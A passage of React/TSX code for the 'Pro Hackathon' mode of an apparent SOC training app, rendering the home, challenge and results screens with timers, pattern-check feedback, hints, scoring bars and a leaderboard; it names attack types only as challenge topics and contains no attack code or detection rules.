                <span className="truncate font-semibold">{r.name}{r.isMe ? " (you)" : ""}</span>
                <MasterBadge show={r.isMaster} />
              </span>
              <span className="text-sm text-[var(--dim)]">Grade {r.grade}{r.timeSeconds != null ? ` · ${fmt(r.timeSeconds)}` : ""}</span>
              <b>{r.score}</b>
            </li>))}</ol>}
    </div>
  );

  if (screen === "home") {
    return (
      <section className="mt-4">
        <div className="rounded-3xl bg-gradient-to-br from-[#1a0533] via-[#312e81] to-[#7c2d12] p-5 text-white ring-1 ring-[var(--border)]">
          <p className="font-mono text-xs tracking-widest text-fuchsia-200">PRO MODE · 3-PHASE SOC LOOP · WRITE REAL DETECTIONS</p>
          <h2 className="mt-2 text-2xl font-bold">🏆 Pro Hackathon</h2>
          <p className="mt-2 text-white/90">Like a real SOC hackathon, in your browser. You write Sigma, SPL, KQL, YARA and Python — we check your answers with forgiving rules (your code is never run).</p>
          <div className="mt-4 grid gap-3 sm:grid-cols-3">
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 1 · Detection Engineering</b><p className="mt-1 text-sm text-white/85">Noisy raw logs (Windows, Sysmon, Nginx, cloud JSON). Write Sigma / SPL / KQL / YARA / Python parser to catch the attack.</p></div>
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 2 · Broken Playbook</b><p className="mt-1 text-sm text-white/85">Noisy SIEM, hanging regex, crashing threat-intel script, broad rule. Fix them — stop false alerts, keep real attacks.</p></div>
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 3 · Live Attack / IR</b><p className="mt-1 text-sm text-white/85">Live attack feed: brute force → lateral movement, DNS tunnelling, ransomware C2. Map MITRE, write containment + report.</p></div>
          </div>
          <div className="mt-4 rounded-2xl bg-black/30 p-4">
            <b>Scoring matrix /1000</b>
            <div className="mt-2">{bars({ tp: 0, fp: 0, mitre: 0 }, 0)}</div>
            <p className="mt-2 text-xs text-white/70">Speed = finish fast vs your chosen duration + fewer tries. Partial credit for every check you pass.</p>
          </div>
          <p className="mt-4 font-semibold">Choose your duration:</p>
          <div className="mt-2 flex flex-wrap gap-2">
            {([[45, "⚡ Quick · 45 min"], [120, "🎯 Standard · 2 hours"], [240, "🏆 Full · 4 hours"]] as const).map(([mins, label]) => (
              <button key={mins} type="button" onClick={() => setDuration(mins)} aria-pressed={duration === mins}
                className={`min-h-12 rounded-full px-5 py-3 font-bold ring-1 ${duration === mins ? "bg-white text-[#312e81]" : "bg-white/10 ring-white/40"}`}>{label}</button>
            ))}
          </div>
          <p className="mt-3 text-sm text-white/85">
            {q.data?.myBest
              ? <>Your best: <b>{q.data.myBest.score}/1000 (Grade {q.data.myBest.grade})</b> · Rank <b>#{q.data.myRank}</b> of {q.data.totalPlayers} · Attempts {q.data.myBest.attempts}</>
              : "You have not played Pro mode yet. XP is paid once on your first finish (Grade S = 500 XP)."}
          </p>
          <button type="button" onClick={start} disabled={q.isPending}
            className="mt-4 min-h-12 rounded-full bg-white px-6 py-3 font-bold text-[#312e81]">
            ▶ Start Pro Hackathon ({PRO_CHALLENGES.length} challenges)
          </button>
        </div>
        {boardList}
      </section>
    );
  }

  if (screen === "result") {
    const total = Math.min(1000, Math.round(earned.tp + earned.fp + earned.mitre) + speedScore);
    const grade = result?.grade ?? gradeOf(total);
    const phaseScore = (p: number) => {
      const rows = locked.filter((_l, i) => PRO_CHALLENGES[i]?.phase === p);
      const got = rows.reduce((n, l) => n + l.passed, 0);
      const max = rows.reduce((n, l) => n + l.total, 0);
      return max ? Math.round((got / max) * 100) : 0;
    };
    const cats: [string, number][] = [["True positives", earned.tp / MAX.tp], ["False-positive control", earned.fp / MAX.fp], ["MITRE + remediation", earned.mitre / MAX.mitre], ["Speed", speedScore / SPEED_MAX]];
    const sorted = [...cats].sort((a, b) => b[1] - a[1]);
    return (
      <section className="mt-4">
        <div className="rounded-3xl bg-gradient-to-br from-[#1a0533] via-[#312e81] to-[#7c2d12] p-6 text-white ring-1 ring-fuchsia-400/50">
          <p className="text-4xl" aria-hidden="true">{result?.myRank === 1 ? "🏆" : "🏁"}</p>
          <p className="mt-1 font-mono text-[11px] tracking-[0.25em] text-fuchsia-200 uppercase">SOCShield Academy · Pro Hackathon</p>
          <h2 className="mt-2 text-2xl font-bold">{props.name} — Grade {grade}</h2>
          <p className="mt-2 text-lg">Score <b>{total}/1000</b> · Time <b>{fmt(elapsed)}</b> of {duration} min target</p>
          {result && <p className="mt-1 text-sm text-white/85">Rank <b>#{result.myRank}</b> of {result.totalPlayers} · Best <b>{result.bestScore}/1000</b>
            {result.xpAwarded > 0 ? <> · <b className="text-emerald-300">+{result.xpAwarded} XP</b></> : <> · XP already earned on first finish</>}</p>}
          <div className="mt-4">{bars(earned, speedScore)}</div>
          <div className="mt-4 grid gap-2 sm:grid-cols-3 text-sm">
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 1 Detection</b><p className="text-xl font-black">{phaseScore(1)}%</p></div>
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 2 Debugging</b><p className="text-xl font-black">{phaseScore(2)}%</p></div>
            <div className="rounded-2xl bg-white/10 p-3"><b>Phase 3 Live IR</b><p className="text-xl font-black">{phaseScore(3)}%</p></div>
          </div>
          <p className="mt-3 text-sm text-white/90">💪 Strength: <b>{sorted[0]?.[0]}</b> · 🎯 Improve next: <b>{sorted[sorted.length - 1]?.[0]}</b></p>
        </div>
        <div className="mt-4 flex flex-wrap gap-2">
          <button type="button" onClick={start} className="min-h-12 rounded-full bg-[var(--accent)] px-6 py-3 font-bold text-[var(--on-accent)]">↻ Play again</button>
          <button type="button" onClick={() => {
              const t = `🏆 SOCShield Academy Pro Hackathon: I scored ${total}/1000 (Grade ${grade}) in the 3-phase SOC loop${result ? `, rank #${result.myRank}` : ""}!`;
              void navigator.clipboard?.writeText(t).then(() => props.onNotice("Result copied — paste it anywhere to share."), () => props.onNotice(t));
            }} className="min-h-12 rounded-full px-5 py-3 font-semibold ring-1 ring-[var(--border)]">📋 Copy result</button>
          <button type="button" onClick={() => setScreen("home")} className="min-h-12 rounded-full px-5 py-3 font-semibold ring-1 ring-[var(--border)]">Leaderboard</button>
        </div>
        {boardList}
      </section>
    );
  }

  if (!ch) return null;
  const remaining = duration * 60 - elapsed;
  const phaseName = ch.phase === 1 ? "Phase 1 · Detection Engineering" : ch.phase === 2 ? "Phase 2 · Broken Playbook Debugging" : "Phase 3 · Live Attack / IR";
  return (
    <section className="mt-4 rounded-3xl bg-[#0b1220] p-5 text-white ring-1 ring-[var(--border)]" aria-label="Pro Hackathon run">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <b>🏆 Pro · Challenge {idx + 1}/{PRO_CHALLENGES.length}</b>
        <span className={`font-mono font-bold ${remaining < 300 ? "text-red-300" : "text-cyan-200"}`}>
          ⏱ {remaining >= 0 ? `${fmt(remaining)} left` : `+${fmt(-remaining)} overtime`} · {fmt(elapsed)} used
        </span>
      </div>
      <div className="mt-2 h-2.5 overflow-hidden rounded-full bg-white/15">
        <div className="h-full bg-gradient-to-r from-fuchsia-400 to-amber-400 transition-all" style={{ width: `${(idx / PRO_CHALLENGES.length) * 100}%` }} />
      </div>
      <div className="mt-3 rounded-2xl bg-white/5 p-3">
        <p className="mb-2 text-xs text-white/70">Live score estimate <b className="text-white">{liveTotal}/1000</b> (speed drops as time passes)</p>
        {bars(earned, speedScore)}
      </div>
      {paused ? (
        <div className="mt-6 text-center">
          <p className="text-lg font-bold">⏸ Paused — timer stopped</p>
          <button type="button" onClick={() => setPaused(false)} className="mt-3 min-h-12 rounded-full bg-[var(--accent)] px-6 py-3 font-bold text-[var(--on-accent)]">▶ Resume</button>
        </div>
      ) : (
        <>
          <p className="mt-4 font-mono text-xs tracking-widest text-fuchsia-200">{ch.glyph} {phaseName.toUpperCase()}</p>
          <h3 className="mt-1 text-xl font-bold">{ch.title}</h3>
          <p className="mt-2 text-sm text-white/90">{ch.story}</p>
          <div className="mt-3 overflow-x-auto rounded-xl bg-black/50 p-3 font-mono text-xs leading-6 text-emerald-200" aria-label="Logs">
            {(ch.live ? ch.logs.slice(0, revealed) : ch.logs).map((l) => <div key={l} className="whitespace-pre-wrap break-all">{l}</div>)}
            {ch.live && revealed < ch.logs.length && (
              <button type="button" onClick={() => setRevealed((r) => Math.min(ch.logs.length, r + 1))}
                className="mt-2 min-h-10 rounded-full bg-red-500/30 px-4 py-2 font-sans font-bold text-red-100 ring-1 ring-red-400/60">
                🔴 Reveal next live event ({revealed}/{ch.logs.length})
              </button>
            )}
          </div>
          {ch.alerts && checked && (
            <p role="status" className="mt-3 rounded-xl bg-cyan-500/20 px-3 py-2 text-sm font-semibold text-cyan-100">
              📉 Alert simulation: {ch.alerts[0].toLocaleString()} alerts → {passedCount >= Math.ceil(ch.checks.length * 0.6) ? ch.alerts[1] : "still noisy — fix more checks"} after your fix
            </p>
          )}
          <p className="mt-3 font-semibold">{ch.task}</p>
          <label className="mt-3 block text-sm font-semibold" htmlFor="pro-editor">Your code / rule / report (we check patterns, never run it)</label>
          <textarea id="pro-editor" value={text} onChange={(e) => setText(e.target.value)} rows={12} spellCheck={false}
            className="mt-1 w-full rounded-xl bg-black/60 p-3 font-mono text-sm leading-6 text-cyan-100 ring-1 ring-white/25 focus:outline-none focus:ring-2 focus:ring-fuchsia-400" />
          {checked && (
            <div className="mt-3 rounded-xl bg-white/5 p-3" role="status">
              <b>{passedCount}/{ch.checks.length} checks passed</b>
              <ul className="mt-2 grid gap-1 text-sm">
                {ch.checks.map((k, i) => (
                  <li key={k.label} className={checked[i] ? "text-emerald-300" : "text-red-300"}>
                    {checked[i] ? "✅" : "❌"} {k.label} <span className="text-white/50">({k.cat === "tp" ? "True Positive" : k.cat === "fp" ? "False Positive" : "MITRE/Remediation"})</span>
                  </li>
                ))}
              </ul>
              {!canContinue && <p className="mt-2 text-sm text-amber-200">Fix the ❌ items and Check again. After 3 tries you can continue with partial credit.</p>}
              {canContinue && <p className="mt-2 text-sm text-emerald-200">Good enough to continue — or Check again to earn more points first.</p>}
            </div>
          )}
          {showSample && (
            <div className="mt-3 rounded-xl bg-emerald-500/10 p-3">
              <b className="text-emerald-200">Sample correct answer</b>
              <pre className="mt-1 overflow-x-auto whitespace-pre-wrap font-mono text-xs leading-5 text-emerald-100">{ch.sample}</pre>
            </div>
          )}
          <div className="mt-4 flex flex-wrap gap-2">
            <button type="button" onClick={check} className="min-h-12 rounded-full bg-[var(--accent)] px-6 py-3 font-bold text-[var(--on-accent)]">✓ Check my answer{tries ? ` (try ${tries + 1})` : ""}</button>
            {canContinue && (
              <button type="button" onClick={() => lockAndNext(false)} className="min-h-12 rounded-full bg-emerald-500 px-6 py-3 font-bold text-white">
                {idx + 1 >= PRO_CHALLENGES.length ? "Finish Pro Hackathon 🏆" : "Lock score & next ▶"}
              </button>
            )}
            <button type="button" onClick={() => setShowHint(true)} className="min-h-12 rounded-full px-5 py-3 font-semibold ring-1 ring-white/40">💡 Hint</button>
            {(tries >= 3 || (checked !== null && passedCount === ch.checks.length)) && !showSample && (
              <button type="button" onClick={() => setShowSample(true)} className="min-h-12 rounded-full px-5 py-3 font-semibold ring-1 ring-emerald-400/60">👀 Sample answer</button>
            )}
            <button type="button" onClick={() => lockAndNext(true)} className="min-h-12 rounded-full px-5 py-3 font-semibold text-white/70">Skip (0 pts)</button>
            <button type="button" onClick={() => setPaused(true)} className="min-h-12 rounded-full px-5 py-3 font-semibold ring-1 ring-white/40">⏸ Pause</button>
            <button type="button" onClick={() => setScreen("home")} className="min-h-12 rounded-full px-5 py-3 font-semibold text-white/70">Quit run</button>
          </div>
          {showHint && <p className="mt-2 text-sm text-cyan-200">💡 {ch.hint}</p>}
        </>
      )}
    </section>
  );
}
